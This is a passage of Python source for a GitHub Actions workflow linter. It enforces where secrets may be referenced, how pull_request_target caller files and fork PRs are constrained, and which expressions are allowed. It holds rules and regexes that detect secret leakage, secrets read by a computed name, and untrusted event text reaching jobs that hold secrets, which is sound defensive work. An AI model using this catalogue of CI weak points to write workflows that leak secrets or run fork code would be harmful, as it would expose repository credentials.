                    f"(it may check out only `repository: {OWN_CHECKOUT['repository']}` with `ref: {OWN_CHECKOUT['ref']}`)"
                )
        elif w.get("ref") != spec["ref"] or w.get("repository") is not None:
            out.append(f"L2 {name}: holder {j!r} checks out with a `ref` or a `repository` other than the base's own (the `ref` must be {spec['ref']!r})")
        if w.get("persist-credentials") is not False:
            out.append(f"L2 {name}: holder {j!r}: the checkout must set `persist-credentials: false`")
    if mentions_any_secret({x: v for x, v in s.items() if x != "env"}):
        out.append(f"L2 {name}: holder {j!r} step {k + 1} names the secret outside its `env:` (in `run`, `with`, `if` or its name)")
    env = s.get("env") or {}
    if any(mentions_secret(env, o) for o in SECRETS if o != spec["secret"]):
        out.append(f"L2 {name}: holder {j!r} step {k + 1} names a secret other than its own {spec['secret']} in its `env:`")
    if mentions_any_secret(env) and not STAGED_SCRIPT_RUN.fullmatch(str(s.get("run", "")).strip()):
        out.append(f"L2 {name}: holder {j!r} step {k + 1} passes the secret to something other than one staged script")
    judged = [v for key, v in env.items() if not (spec.get("input_env", {}).get(key) and v == INPUT_EXPRESSION)]  # the one place an input may be read, judged by shape_findings
    out += expression_findings(name, wf, j, f"step {k + 1} `env:`", judged, spec)
    return out


def expression_findings(name, wf, j, where, values, spec):
    """The expressions of a holder's `env:` values and `outputs:`, each judged by HOLDER_EXPRESSION and then by what it points at:
    `secrets.<X>` only the holder's own secret; `needs.<k>.outputs.<x>` and `needs.<k>.result` only where `<k>` is a HOLDER_SHAPE job of THIS workflow whose own `outputs:` are all step
    outputs of steps that run a staged script (so a helper job that copies event text into its outputs cannot be relayed into a holder); `steps.<id>.outputs.<x>` only where `<id>` is a step of
    the holder's own job."""
    out = []
    own_steps = {s.get("id") for s in wf["jobs"][j].get("steps", []) if s.get("id")}
    for v in values:
        for body in EXPR_BODY.findall(str(v)):
            e = " ".join(body.split())
            if e in spec.get("job_output_expressions", ()):
                ok = e.split(".")[1] in own_steps  # the entry's one step output, named exactly (its name is not a word of the general pattern)
            elif HOLDER_EXPRESSION.fullmatch(e) is None:
                ok = False
            elif e.startswith("secrets."):
                ok = e == f"secrets.{spec['secret']}"
            elif (m := NEEDS_REF.fullmatch(e)) is not None:
                ok = (name, m.group(1)) in HOLDER_SHAPE and m.group(1) in wf["jobs"] and provider_outputs_are_script_outputs(wf["jobs"][m.group(1)])
            elif (m := STEPS_REF.fullmatch(e)) is not None:
                ok = m.group(1) in own_steps
            else:
                ok = True
            if not ok:
                out.append(
                    f"L2 {name}: holder {j!r} {where} holds `${{{{ {e} }}}}`, which is not on the holder allow-list (its own secret, github.token, the output or result of a holder job of this workflow, its own step's output)"
                )
    return out


def key_name(k):
    return "on" if k is True else str(k)  # YAML 1.1 reads the key `on` as a boolean


def key_findings(name, where, node, allowed):
    """Every key of the mapping `node` that is not in `allowed` is a finding that names it: the holder shape is an allow-list of keys, so a key nobody thought of (`if`, `continue-on-error`,
    `shell`, `working-directory`, `container`, `services`, `env`, `strategy`...) is refused by being absent from the list."""
    if not isinstance(node, dict):
        return []
    return [
        f"L2 {name}: {where} has the key {key_name(k)!r}, which is not on this holder's allow-list of keys {sorted(allowed)}"
        for k in node
        if key_name(k) not in allowed
    ]


def holder_key_findings(name, j, job, spec):
    """The allow-list at the levels of one holder job: its job keys, and per step the checkout's keys and `with:` keys or the script step's keys and `env:` keys."""
    keys = spec["keys"]
    out = key_findings(name, f"holder {j!r}", job, keys["job"])
    for k, s in enumerate(job.get("steps", [])):
        if not isinstance(s, dict):
            continue
        where = f"holder {j!r} step {k + 1}"
        if str(s.get("uses", "")).startswith("actions/checkout@"):
            out += key_findings(name, where, s, keys["checkout"]) + key_findings(name, f"{where} `with:`", s.get("with"), keys["with"])
        else:
            out += key_findings(name, where, s, keys["script"]) + key_findings(name, f"{where} `env:`", s.get("env"), keys["env"])
    return out


def holder_job_findings(name, wf, j, job, spec):
    out = holder_key_findings(name, j, job, spec)
    if events(wf) != spec["triggers"]:
        out.append(
            f"L2 {name}: holder {j!r}: the workflow has triggers {sorted(events(wf))} (this holder's workflow runs on {sorted(spec['triggers'])} alone)"
        )
    if job.get("runs-on") != LITERAL:
        out.append(f"L2 {name}: holder {j!r} runs-on {job.get('runs-on')!r} (must be the literal {LITERAL})")
    if not job.get("environment"):
        out.append(f"L2 {name}: holder {j!r} names no `environment:` (the secret's scope)")
    elif job["environment"] != spec["environment"]:
        out.append(f"L2 {name}: holder {j!r} names the environment {job['environment']!r} (the secret's scope is {spec['environment']!r})")
    perms = job.get("permissions")
    if not isinstance(perms, dict) or not perms or any(v != "read" for v in perms.values()):
        out.append(f"L2 {name}: holder {j!r} must declare `permissions:` with read values only (has {perms!r})")
    if runs_pr_code(wf, job):
        out.append(f"L2 {name}: holder {j!r} runs PR code")
    if "if" in job and mentions_any_secret(job["if"]):
        out.append(f"L2 {name}: holder {j!r} names the secret in its `if`")
    if mentions_any_secret(job.get("env") or {}):
        out.append(f"L2 {name}: holder {j!r} names the secret in a job-level `env:` (every step would hold it)")
    out += expression_findings(name, wf, j, "`outputs:`", (job.get("outputs") or {}).values(), spec)
    steps = job.get("steps", [])
    for k, s in enumerate(steps):
        out += holder_step_findings(name, wf, j, k, s, spec)
    shape_ok = (
        len(steps) == 2
        and str(steps[0].get("uses", "")).startswith("actions/checkout@")
        and "run" in steps[1]
        and holder_run(spec).fullmatch(str(steps[1]["run"]).strip()) is not None
        and mentions_secret(steps[1].get("env") or {}, spec["secret"])
    )
    if not shape_ok:
        out.append(
            f"L2 {name}: holder {j!r} must have exactly two steps: actions/checkout, then one `run:` of {spec['script']}"
            f"{' ' + spec['subcommand'] if spec['subcommand'] else ''} (numeric options only) that holds the secret in its `env:` "
            f"(has {len(steps)} step(s)); any other step runs beside the secret"
        )
    return out


def declared_workflow_call(wf):
    """`on.workflow_call` of the workflow as a mapping (empty when the trigger is not a mapping or `workflow_call` holds none)."""
    on = wf.get("on", wf.get(True))
    wc = on.get("workflow_call") if isinstance(on, dict) else None
    return wc if isinstance(wc, dict) else {}


def shared_declaration_findings(name, wf, spec):
    """`on.workflow_call` of the shared file, exactly: only the keys `inputs` and `secrets`; the inputs are exactly the entry's, each declared exactly as the entry's `input_pin` says (type,
    `required` and default, with an optional string `description` and no other key: the input is optional, and with none passed nothing is suppressed); the secrets are exactly the
    entry's, each `{required: true}` and nothing else."""
    out = []
    wc = declared_workflow_call(wf)
    out += key_findings(name, "`on.workflow_call`", wc, spec["workflow_call_keys"])
    inputs, secrets = wc.get("inputs"), wc.get("secrets")
    if not isinstance(inputs, dict) or sorted(map(key_name, inputs)) != sorted(spec["inputs"]):
        out.append(f"L2 {name}: declares workflow_call inputs {sorted(map(key_name, inputs)) if isinstance(inputs, dict) else inputs!r} (this file declares exactly {sorted(spec['inputs'])})")
    else:
        for iname, pin in spec["input_pin"].items():
            decl = inputs[iname]
            body = {k: v for k, v in decl.items() if k != "description"} if isinstance(decl, dict) else None
            exact = body is not None and body == pin and all(type(body[k]) is type(v) for k, v in pin.items())
            if not exact or not isinstance(decl.get("description", ""), str):
                out.append(
                    f"L2 {name}: declares workflow_call input {iname!r} as {decl!r} (this file declares exactly {pin!r}, with an optional string `description`: "
                    f"optional, and with none passed nothing is suppressed)"
                )
    if not isinstance(secrets, dict) or sorted(map(key_name, secrets)) != sorted(spec["declared_secrets"]) or any(v != {"required": True} for v in secrets.values()):
        out.append(
            f"L2 {name}: declares workflow_call secrets {sorted(map(key_name, secrets)) if isinstance(secrets, dict) else secrets!r} "
            f"(this file declares exactly {sorted(spec['declared_secrets'])}, each as `required: true` and nothing else)"
        )
    return out


def shared_outputs_findings(name, wf, j, spec):
    """The shared file's one output, exactly: `on.workflow_call.outputs` holds exactly the entry's keys, each `{value: <the entry's expression>}` with an optional
    string `description` and no other key; the job's `outputs:` is exactly the entry's mapping (each value exactly the entry's expression); and the script step (step 2) carries the id the
    entry names (the job output reads that step) while the checkout step carries none. A second output, another value, a spacing variant or a literal is a finding."""
    out = []
    outputs = declared_workflow_call(wf).get("outputs")
    want = spec["call_outputs"]
    if not isinstance(outputs, dict) or sorted(map(key_name, outputs)) != sorted(want):
        out.append(f"L2 {name}: declares workflow_call outputs {sorted(map(key_name, outputs)) if isinstance(outputs, dict) else outputs!r} (this file declares exactly {sorted(want)})")
    else:
        for oname, expr in want.items():
            decl = outputs[oname]
            body = {k: v for k, v in decl.items() if k != "description"} if isinstance(decl, dict) else None
            if body != {"value": expr} or not isinstance(body["value"], str) or not isinstance(decl.get("description", ""), str):
                out.append(f"L2 {name}: declares workflow_call output {oname!r} as {decl!r} (this file declares exactly `value: {expr}`, with an optional string `description` and no other key)")
    job = (wf["jobs"].get(j) or {})
    jo = job.get("outputs") if isinstance(job, dict) else None
    if jo != spec["job_outputs"] or not (isinstance(jo, dict) and all(isinstance(v, str) for v in jo.values())):
        out.append(f"L2 {name}: job {j!r} has `outputs:` {jo!r} (this file's job has exactly {spec['job_outputs']!r})")
    steps = job.get("steps") if isinstance(job, dict) else None
    ids = [(s.get("id") if isinstance(s, dict) else None) for s in steps] if isinstance(steps, list) else []
    if ids != [None, spec["output_step_id"]]:
        out.append(f"L2 {name}: the step ids of {j!r} are {ids!r} (the script step, step 2, has the id {spec['output_step_id']!r} and the checkout step none)")
    return out


def shared_job_findings(name, wf, j, spec):
    """The shared file has exactly ONE job (so REQ-OWN-CHECKOUT holds by construction: no other job exists to check out the caller's repository or a PR head), and no job calls another
    workflow: a job with `uses:` or `secrets:` (`secrets: inherit` among them) is refused for that, with its own reason."""
    out = [] if j in wf["jobs"] else [f"L2 {name}: the file has no job {j!r} (the holder this file is named for)"]
    for other, job in wf["jobs"].items():
        if other != j:
            out.append(f"L2 {name}: job {other!r}: this file has exactly one job, {j!r} (a second job is not on the allow-list)")
        if isinstance(job, dict) and ("uses" in job or "secrets" in job):
            out.append(
                f"L2 {name}: job {other!r} calls another workflow (`uses:`) or passes `secrets:` (`secrets: inherit` among them): "
                f"this file calls no other workflow and passes its secret to none"
            )
    return out


def string_positions(node, path=()):
    """[(path, kind, text)] for every string of the document, keys and values, with the path of mapping keys and list indexes that leads to it."""
    out = []
    if isinstance(node, dict):
        for k, v in node.items():
            out += [(path + (key_name(k),), "key", str(k))] if isinstance(k, str) else []
            out += string_positions(v, path + (key_name(k),))
    elif isinstance(node, list):
        for i, v in enumerate(node):
            out += string_positions(v, path + (i,))
    elif isinstance(node, str):
        out.append((path, "value", node))
    return out


def shared_expression_findings(name, wf, j, spec):
    """Where an expression may be, in the shared file. `inputs` (any spelling) is read in exactly ONE place: the value of the single declared env key of the script step, as exactly
    `${{ inputs.allowed_terms }}`. Any other `${{ }}` is allowed only as the checkout's `repository` and `ref` (their exact form is judged by L2 (c) and (d)), as a value of the script
    step's `env:` (judged by the holder's expression allow-list) and as the value of the entry's one `workflow_call` output and of its one job output, each exactly the entry's expression."""
    (env_key,) = spec["input_env"]
    at = ("jobs", j, "steps", 1, "env", env_key)
    own_outputs = {("on", "workflow_call", "outputs", o, "value"): e for o, e in spec["call_outputs"].items()} | {("jobs", j, "outputs", o): e for o, e in spec["job_outputs"].items()}
    out = []
    for path, kind, text in string_positions(wf):
        bodies = EXPR_BODY.findall(text)
        if not bodies:
            continue
        where = ".".join(str(x) for x in path)
        if kind == "value" and own_outputs.get(path) == text:
            continue  # the entry's one output, each at its one place and exactly this expression (shared_outputs_findings judges the rest)
        if any(INPUTS_WORD.search(b) for b in bodies) and not (kind == "value" and path == at and text == INPUT_EXPRESSION):
            out.append(
                f"L2 {name}: `inputs` is read at {where}, which is not on the allow-list (this file reads an input in one place only: the value of the script step's env key "
                f"{env_key}, exactly `{INPUT_EXPRESSION}`)"
            )
        elif kind == "key" or not (path[:5] == ("jobs", j, "steps", 1, "env") or path[:4] == ("jobs", j, "steps", 0) and path[4:5] == ("with",)):
            out.append(f"L2 {name}: an expression at {where} is not on the allow-list (only the checkout's `repository` and `ref` and the script step's `env:` values may hold one)")
    return out


def shared_input_env_findings(name, wf, j, spec):
    """The script step's env MUST hold the declared input's key with exactly `${{ inputs.allowed_terms }}`: a missing key, a literal list or any other value is a finding (without it
    one allowed-terms list would apply to every caller, or none could be passed)."""
    (env_key,) = spec["input_env"]
    steps = (wf["jobs"].get(j) or {}).get("steps")
    step = steps[1] if isinstance(steps, list) and len(steps) > 1 else None
    env = step.get("env") if isinstance(step, dict) else None
    value = env.get(env_key) if isinstance(env, dict) else None
    if value == INPUT_EXPRESSION:
        return []
    return [f"L2 {name}: the script step (step 2 of {j!r}) must set the env key {env_key} to exactly `{INPUT_EXPRESSION}` (has {value!r}); the key is required"]


def shared_shape_findings(name, wf):
    """For a file whose holder entry declares `inputs` (the shared file): the declarations, the one job, the YAML features and the expression positions (the functions above). The YAML
    findings (`wf.features`) come from the node level of the file's own text."""
    out = []
    for (n, j), spec in HOLDER_SHAPE.items():
        if n != name or not spec.get("strict"):
            continue
        out += [f"L2 {name}: line {line}: {what} (the shared file may have no merge key, anchor, alias, explicit tag, duplicate or colliding key or YAML 1.1-only boolean)" for what, line in wf.features] if hasattr(wf, "features") else []
        out += shared_job_findings(name, wf, j, spec) + shared_declaration_findings(name, wf, spec) + shared_expression_findings(name, wf, j, spec)
        out += shared_input_env_findings(name, wf, j, spec)
        out += shared_outputs_findings(name, wf, j, spec)
    return out


def without_declared_secrets(name, wf, top):
    """`top` (the workflow-level keys) without `on.workflow_call.secrets`, for a file whose holder entry declares secrets: that declaration is where the caller's secret is NAMED, and
    shared_shape_findings pins it. Anywhere else in a workflow-level key the name is still a finding."""
    if not any(n == name and "declared_secrets" in spec for (n, _j), spec in HOLDER_SHAPE.items()):
        return top
    top = dict(top)
    for key in ("on", True):
        on = top.get(key)
        if isinstance(on, dict) and isinstance(on.get("workflow_call"), dict):
            top[key] = {**on, "workflow_call": {k: v for k, v in on["workflow_call"].items() if k != "secrets"}}
    return top


def l2_secret_findings(name, wf):
    """L2 (d). Each secret of SECRETS is held by the named job(s) of L2_SECRET_EXCEPTIONS and by no one else, and each holder has exactly the shape HOLDER_SHAPE gives it:
    (1) no workflow-level key (`env`, `concurrency`, ...) and no other job names a secret (any case), and no other job reads `secrets` by a computed name (`secrets[...]`, `toJSON(secrets)`);
    (2) a named holder is in a workflow whose triggers are exactly its entry's, runs on the literal runner, names its own `environment:`, declares `permissions:` with read values only,
        runs no PR code, uses no action but actions/checkout (with no `repository`, `persist-credentials: false`, and no `ref` unless its entry names one: the default branch, for the
        workflow whose events would otherwise check out a PR merge commit; a holder named in L2_OWN_CHECKOUT instead checks out exactly `repository: ${{ job.workflow_repository }}` with
        `ref: ${{ job.workflow_sha }}`), and names its ONE secret only in the `env:` of a step whose `run:` is its one staged script and
        subcommand (`python3 .github/workflows/scripts/<name>.py [<subcommand>]`): never in `run:`, `with:`, a job-level `env:` or a step `if:`, and no other secret beside it;
    (3) a holder's step `env:` values and its job `outputs:` hold only github.token, its own secret, the output or result of a HOLDER_SHAPE job of the same workflow whose outputs are
        script outputs, its own step's output, and an input its entry declares (expression_findings): a helper job that copies the event's text into its outputs is not a holder, so it
        cannot be relayed into one.
    (4) a file whose entry declares `inputs` and `declared_secrets` (the shared file; shared_shape_findings) holds the entry's job and declares in `on.workflow_call` exactly those inputs
        and those secrets (each `required: true`); the secret's name is read as that declaration and is a finding anywhere else in a workflow-level key (without_declared_secrets).
        LIMIT of (3): what a staged script writes to its outputs is the script's business, pinned by its own tests; no text lint sees it.
    (5) every holder's entry is an ALLOW-LIST of keys at the levels of its workflow, job, checkout step, checkout `with:`, script step and script `env:` (holder_key_findings, key_findings):
        a key not listed is a finding that names it. The shared file's entry (`strict`) adds exactly one job, the node-level YAML findings, the input and secret declarations pinned, the one place
        an `inputs` expression may be, and no other `${{ }}` outside the checkout's `repository` and `ref` and the script step's `env:` (shared_shape_findings).
    LIMITS: names are read by spelling; the pin of the `actions/checkout` action is not checked; a script that echoes its environment is outside what a workflow lint can see (the script's own tests pin that it prints no secret); `secrets: inherit`
    and a job's `uses:` of a reusable workflow are not followed (each file is read on its own; the shared file is judged as a file, not through a caller); the environments' deployment-branch policy is a repository setting and is not seen."""
    out = shared_shape_findings(name, wf) + (caller_findings(name, wf) if name in CALLER_FILES else [])
    workflow_level = {key_name(k): v for k, v in wf.items()}
    for (n, _j), spec in HOLDER_SHAPE.items():
        if n == name:
            out += key_findings(name, "the workflow", workflow_level, spec["keys"]["workflow"])
    out = list(dict.fromkeys(out))  # one finding per key, however many holders the file has
    top = without_declared_secrets(name, wf, {k: v for k, v in wf.items() if k != "jobs"})
    for s in SECRETS:
        if mentions_secret(top, s):
            out.append(f"L2 {name}: a workflow-level key references the secret {s} (only its named job may)")
    for j, job in wf["jobs"].items():
        if (name, j) in CALLER_SECRET_EXCEPTION_NAMES:
            continue  # the calling job names the secret by name and runs nothing; caller_findings above judges its whole shape
        if (name, j) in L2_SECRET_EXCEPTIONS:
            out += holder_job_findings(name, wf, j, job, HOLDER_SHAPE[(name, j)])
            continue
        out += [f"L2 {name}: job {j!r} references the secret {s} and is not its named holder" for s in SECRETS if mentions_secret(job, s)]
        if any(DYNAMIC_SECRETS.search(b) for b in EXPR_BODY.findall(yaml.safe_dump(job))):
            out.append(f"L2 {name}: job {j!r} reads `secrets` by a computed name (it could read one of {', '.join(SECRETS)})")
    return out


# ---------------------------------------------------------------------------------------------------------------------------------- the calling job
# A repository that calls the shared leak-check workflow carries a thin calling file: one job that has `uses:` and no `steps:`, so it checks out nothing and runs nothing. The file is
# judged by caller_findings, a function over a parsed workflow, so a test can hand it a planted bad shape. Each finding opens with a rule code in brackets, names the file, and
# never prints a value from the file (an allowed word, a secret's value): the codes are CALLER_RULES.
CALLER_FILES = {"leak-check.yml": "leak-check"}  # file name -> the id of its one calling job (this repository's own caller; the context GitHub shows for a called job is confirmed on the first wiring run, not assumed here)
CALLER_SECRET_EXCEPTION_NAMES = {(f, j) for f, j in CALLER_FILES.items()}  # the (file, job) pairs L2 (d) hands to caller_findings instead of the holder rules
CALLER_TARGET = "740Dave/factlattice/.github/workflows/shared-leak-check.yml"  # the shared file as a caller names it; the `@` that follows is the pin
CALLER_PIN = re.compile(r"[0-9a-f]{40}")
CALLER_TYPES = ("opened", "synchronize", "reopened", "edited")
CALLER_PERMISSIONS = {"contents": "read", "pull-requests": "read"}  # a called job cannot hold more than its caller grants
CALLER_JOB_KEYS = frozenset({"uses", "permissions", "secrets", "with"})
CALLER_WORKFLOW_KEYS = frozenset({"name", "on", "permissions", "concurrency", "jobs"})
CALLER_SECRET_EXPRESSION = "${{ secrets.OVERLAY_READ_TOKEN }}"
CALLER_RULES = (
    "yaml",
    "workflow-key",
    "trigger",
    "types",
    "permissions",
    "job-count",
    "job-key",
    "steps",
    "environment",
    "uses",
    "pin",
    "job-permissions",
    "secrets-inherit",
    "secrets",
    "secret-extra",
    "allowed-terms-literal",
    "allowed-terms-entry",
    "with-key",
)


def caller_allowed_terms_findings(value):
    """[(code, text)] for the `allowed_terms` value of a calling job's `with:`: a string (the shared file's input is a string) holding a literal JSON list, no `${{ }}` expression in it, and per
    entry exactly the keys word, families and citation, with the word and the citation non-empty text and the families a non-empty list of text. Shape only: the words are linted
    by the shared workflow on every run, and the findings never repeat an entry."""
    if not isinstance(value, str):
        return [("allowed-terms-literal", "`allowed_terms` is not a string holding a JSON list (the input is a string)")]
    if "${{" in value:
        return [("allowed-terms-literal", "`allowed_terms` holds an expression, not a literal list")]
    try:
        entries = json.loads(value)
    except ValueError:
        return [("allowed-terms-literal", "`allowed_terms` is not a JSON list")]
    if not isinstance(entries, list):
        return [("allowed-terms-literal", "`allowed_terms` is not a list")]
    out = []
    for i, e in enumerate(entries):
        if not isinstance(e, dict) or set(e) != {"word", "families", "citation"}:
            out.append(("allowed-terms-entry", f"entry {i} is not an object with exactly the keys word, families and citation"))
            continue
        fams = e["families"]
        if not isinstance(e["word"], str) or not e["word"].strip():
            out.append(("allowed-terms-entry", f"entry {i} has no word"))
        if not isinstance(fams, list) or not fams or not all(isinstance(f, str) and f.strip() for f in fams):
            out.append(("allowed-terms-entry", f"entry {i} has no pinned families"))
        if not isinstance(e["citation"], str) or not e["citation"].strip():
            out.append(("allowed-terms-entry", f"entry {i} has no citation"))
    return out


def caller_secret_findings(job):
    """[(code, text)] for the `secrets:` of the calling job: a mapping naming exactly the overlay token, as its own expression, and no other secret; never `inherit`."""
    secrets = job.get("secrets")
    if secrets == "inherit":
        return [("secrets-inherit", "the calling job uses `secrets: inherit` (it must pass the one secret by name)")]
    if not isinstance(secrets, dict):
        return [("secrets", "the calling job does not pass its secret by name in a `secrets:` mapping")]
    out = []
    names = sorted(map(key_name, secrets))
    if OVERLAY_SECRET not in names:
        out.append(("secrets", f"the calling job does not pass {OVERLAY_SECRET}"))
    elif secrets[OVERLAY_SECRET] != CALLER_SECRET_EXPRESSION:
        out.append(("secrets", f"the calling job passes {OVERLAY_SECRET} as something other than `{CALLER_SECRET_EXPRESSION}`"))
    extra = [n for n in names if n != OVERLAY_SECRET]
    if extra:
        out.append(("secret-extra", f"the calling job passes {len(extra)} secret(s) besides {OVERLAY_SECRET} (it passes exactly one)"))
    return out


def caller_with_findings(job):
    """[(code, text)] for the `with:` of the calling job (absent is fine): no input but `allowed_terms`, and that one a literal list of complete entries."""
    if "with" not in job:
        return []
    w = job["with"]
    if not isinstance(w, dict):
        return [("with-key", "the calling job's `with:` is not a mapping")]
    out = [("with-key", f"the calling job passes the input {k!r} (the shared file's one input is `allowed_terms`)") for k in sorted(map(key_name, w)) if k != "allowed_terms"]
    return out + (caller_allowed_terms_findings(w["allowed_terms"]) if "allowed_terms" in w else [])


def caller_job_findings(job):
    """[(code, text)] for the one calling job: its keys, its `uses:` and pin, its permissions, its secrets and its `with:`."""
    out = []
    for k in sorted(map(key_name, job)):
        if k == "steps":
            out.append(("steps", "the calling job has `steps:` (it must check out and run nothing: a calling job has `uses:` alone)"))
        elif k == "environment":
            out.append(("environment", "the calling job sets `environment:` (only the called file's job may; GitHub refuses the keyword on a calling job)"))
        elif k not in CALLER_JOB_KEYS:
            out.append(("job-key", f"the calling job has the key {k!r}, which is not one of {sorted(CALLER_JOB_KEYS)}"))
    uses = job.get("uses")
    if not isinstance(uses, str) or "@" not in uses:
        out.append(("uses", "the calling job's `uses:` is not `<file>@<sha>`"))
    else:
        target, _, pin = uses.partition("@")
        if target != CALLER_TARGET:
            out.append(("uses", f"the calling job calls {target!r}, not {CALLER_TARGET!r}"))
        if not CALLER_PIN.fullmatch(pin):
            out.append(("pin", "the pin after `@` is not a full 40-hexadecimal-digit commit sha (a branch, a tag and a short sha are refused)"))
    if job.get("permissions") != CALLER_PERMISSIONS:
        out.append(("job-permissions", f"the calling job's `permissions:` is not exactly {CALLER_PERMISSIONS!r}"))
    return out + caller_secret_findings(job) + caller_with_findings(job)


def caller_findings(name, wf):
    """The calling file `name` (a key of CALLER_FILES): every defect is one finding `CALLER <file>: [<rule>] <text>` and none prints a value of the file.
    The workflow runs on `pull_request_target` alone, with the types opened, synchronize, reopened and edited (a body-only edit is scanned again); declares `permissions: {}`; holds
    exactly one job, the id CALLER_FILES gives; and that job (caller_job_findings) has `uses:` of the shared file at a full 40-hex sha, no `steps:`, no `environment:`, exactly the
    read permissions, exactly the one secret by name (never `secrets: inherit`), and no input but a literal `allowed_terms`. LIMITS: the pin is read as text, not resolved (that it is
    a commit of the public repository, and holds the file, is not seen offline); a job's `if`, `needs` and the like are refused as keys, not judged."""
    out = [("yaml", f"line {line}: {what}") for what, line in getattr(wf, "features", ())]
    out += [("workflow-key", f"the workflow has the key {key_name(k)!r}, which a calling file may not have") for k in wf if key_name(k) not in CALLER_WORKFLOW_KEYS]
    on = wf.get("on", wf.get(True))
    if events(wf) != {"pull_request_target"}:
        out.append(("trigger", f"the triggers are {sorted(events(wf))} (a calling file runs on `pull_request_target` alone)"))
    else:
        types = on.get("pull_request_target", {}).get("types") if isinstance(on, dict) and isinstance(on.get("pull_request_target"), dict) else None
        missing = [t for t in CALLER_TYPES if not isinstance(types, list) or t not in types]
        if missing:
            out.append(("types", f"the trigger types lack {missing}"))
    if wf.get("permissions") != {}:
        out.append(("permissions", "the workflow-level `permissions:` is not `{}`"))
    jobs = wf["jobs"]
    want = CALLER_FILES[name]
    if list(jobs) != [want]:
        out.append(("job-count", f"the file's jobs are {list(map(str, jobs))} (a calling file has the one job {want!r} and no other)"))
    if want in jobs and isinstance(jobs[want], dict):
        out += caller_job_findings(jobs[want])
    return [f"CALLER {name}: [{code}] {text}" for code, text in out]


# ---------------------------------------------------------------------------------------------------------------------------------- L3
def strip_shell_comments(script):
    """The script without whole-line comments and without a trailing ` # ...` (a naive cut: a `#` inside quotes after a space is cut too, which only makes the
    non-zero-exit check stricter)."""
    return "\n".join(re.sub(r"\s#.*$", "", line) for line in script.splitlines() if not line.lstrip().startswith("#"))


def l3_findings(name, wf):
    """L3. Every job whose `runs-on` is not the literal `ubuntu-latest` (the one that may reach a self-hosted runner) must:
    (a) NOT carry a job-level condition on `github.event` (in its `if:`, either spelling): a condition on the event's PR skips the WHOLE matrix when a fork PR is
        the one that was labelled, so the in-repo candidates go untested;
    (b) `needs` a job of the same workflow that runs `plan_bases.py` (the plan: it drops fork heads in base code) and exports the outputs `forks` and `has_forks`, and the
        workflow's merge job (the job that runs `merge_queue.py merge`) must be passed `--forks` (it dequeues the dropped PRs);
    (c) have as its FIRST step a `run:` step (not a `uses:`, so no checkout before it) that calls `gh api repos/.../pulls/...`, reads `.head.repo.full_name`, and has a
        non-zero `exit` outside comments; the step has no `if:` and no `continue-on-error` (it cannot be skipped or ignored).
    The plan's fork drop itself is pinned in the scripts by test_the_plan_drops_fork_heads_*. LIMITS: names and strings are checked, not evaluated; the first step's script is
    RUN against a fake `gh` by test_the_api_re_check_step_*."""
    out = []
    for j, job in wf["jobs"].items():
        if job.get("runs-on") == LITERAL or (name, j) in CALLER_SECRET_EXCEPTION_NAMES:
            continue  # a calling job has no runner of its own: the shared file's job runs on the literal, which L1 pins there
        cond = re.sub(r"\s+", " ", str(job.get("if", "")))
        if re.search(r"github\s*\.\s*event\b|github\s*\[", cond):
            out.append(
                f"L3 {name}: self-hosted job {j!r} has a job-level condition on `github.event` in its `if` (it would couple every cell to the event's PR, so a labelled fork PR skips them all)"
            )
        needs = job.get("needs") or []
        needs = [needs] if isinstance(needs, str) else needs
        plans = [
            n for n in needs if n in wf["jobs"] and any("plan_bases.py" in str(s.get("run", "")) for s in wf["jobs"][n].get("steps", []))
        ]
        if not plans:
            out.append(f"L3 {name}: self-hosted job {j!r} does not need a job that runs plan_bases.py (the plan that drops fork heads)")
        elif not all({"forks", "has_forks"} <= set(wf["jobs"][n].get("outputs") or {}) for n in plans):
            out.append(f"L3 {name}: self-hosted job {j!r}: the plan job does not export the outputs `forks` and `has_forks`")
        mergers = [
            k
            for k, jb in wf["jobs"].items()
            if any(re.search(r"merge_queue\.py\s+merge\b", str(s.get("run", ""))) for s in jb.get("steps", []))
        ]
        if not mergers or not all(any("--forks" in str(s.get("run", "")) for s in wf["jobs"][k].get("steps", [])) for k in mergers):
            out.append(
                f"L3 {name}: self-hosted job {j!r}: the merge job is not passed `--forks` (nothing would dequeue the fork heads the plan dropped)"
            )
        steps = job.get("steps") or []
        first = steps[0] if steps else {}
        script = strip_shell_comments(str(first.get("run", "")))
        if "uses" in first or not ("gh api" in script and "pulls/" in script and ".head.repo.full_name" in script):
            out.append(
                f"L3 {name}: self-hosted job {j!r} does not start with a `run:` step that calls `gh api .../pulls/<n>` and reads `.head.repo.full_name`"
            )
        elif "if" in first or str(first.get("continue-on-error", False)).lower() not in ("false",):
            out.append(
                f"L3 {name}: self-hosted job {j!r}: its first step has an `if:` or `continue-on-error`, so it can be skipped or ignored"
            )
        elif not re.search(r"\bexit\s+[1-9]", script):
            out.append(f"L3 {name}: self-hosted job {j!r}: its first step has no non-zero `exit`")
    return out


def fork_drop_findings(plan_source, merge_source):
    """The plan's fork drop, in the staged scripts (parsed, not run): `queued_prs` calls `is_fork_head`, and `plan_bases` defines `plan_forks` and calls `queued_forks`."""
    import ast

    out = []
    qp = next((n for n in ast.walk(ast.parse(merge_source)) if isinstance(n, ast.FunctionDef) and n.name == "queued_prs"), None)
    if qp is None or "is_fork_head" not in ast.unparse(qp):
        out.append("queued_prs does not call is_fork_head (a fork head would be planned and tested)")
    pf = next((n for n in ast.walk(ast.parse(plan_source)) if isinstance(n, ast.FunctionDef) and n.name == "plan_forks"), None)
    if pf is None or "queued_forks" not in ast.unparse(pf):
        out.append("plan_bases.plan_forks does not call queued_forks (the dropped fork heads would not be listed for the merge job)")
    return out


# ---------------------------------------------------------------------------------------------------------------------------------- L4
EXPR = re.compile(r"\$\{\{(.*?)\}\}", re.S)
UNTRUSTED = re.compile(r"(?<![\w.])(github\s*\.\s*event\b|github\s*\.\s*head_ref\b|inputs\s*\.)")
# The allow-list of the public set: a whole expression (no operator, no call) that is exactly one of these. Each carries no author text:
#   runner.temp / runner.os / runner.arch   the runner's own paths and platform
#   matrix.base / matrix.pr / matrix.head   values the plan job (base code) builds: a configured base branch name, an integer, a 40-hex sha
#   github.run_id / github.run_attempt / github.run_number   integers
#   github.repository / github.workspace    the repository's full name and the runner's checkout path
#   github.event_name                       one of GitHub's fixed event names
# NOT allowed, on purpose: env.* (re-expands what an env entry holds: the classic injection), steps.*.outputs.* (no public step outputs a digit or a sha yet; add one here
# with that justification), github.ref_name / github.head_ref / github.event.* / inputs.*, toJSON(...), format(...), any operator.
ALLOWED_EXPRESSIONS = re.compile(
    r"runner\.(temp|os|arch)|matrix\.(base|pr|head)|github\.(run_id|run_attempt|run_number|repository|workspace|event_name)"
)


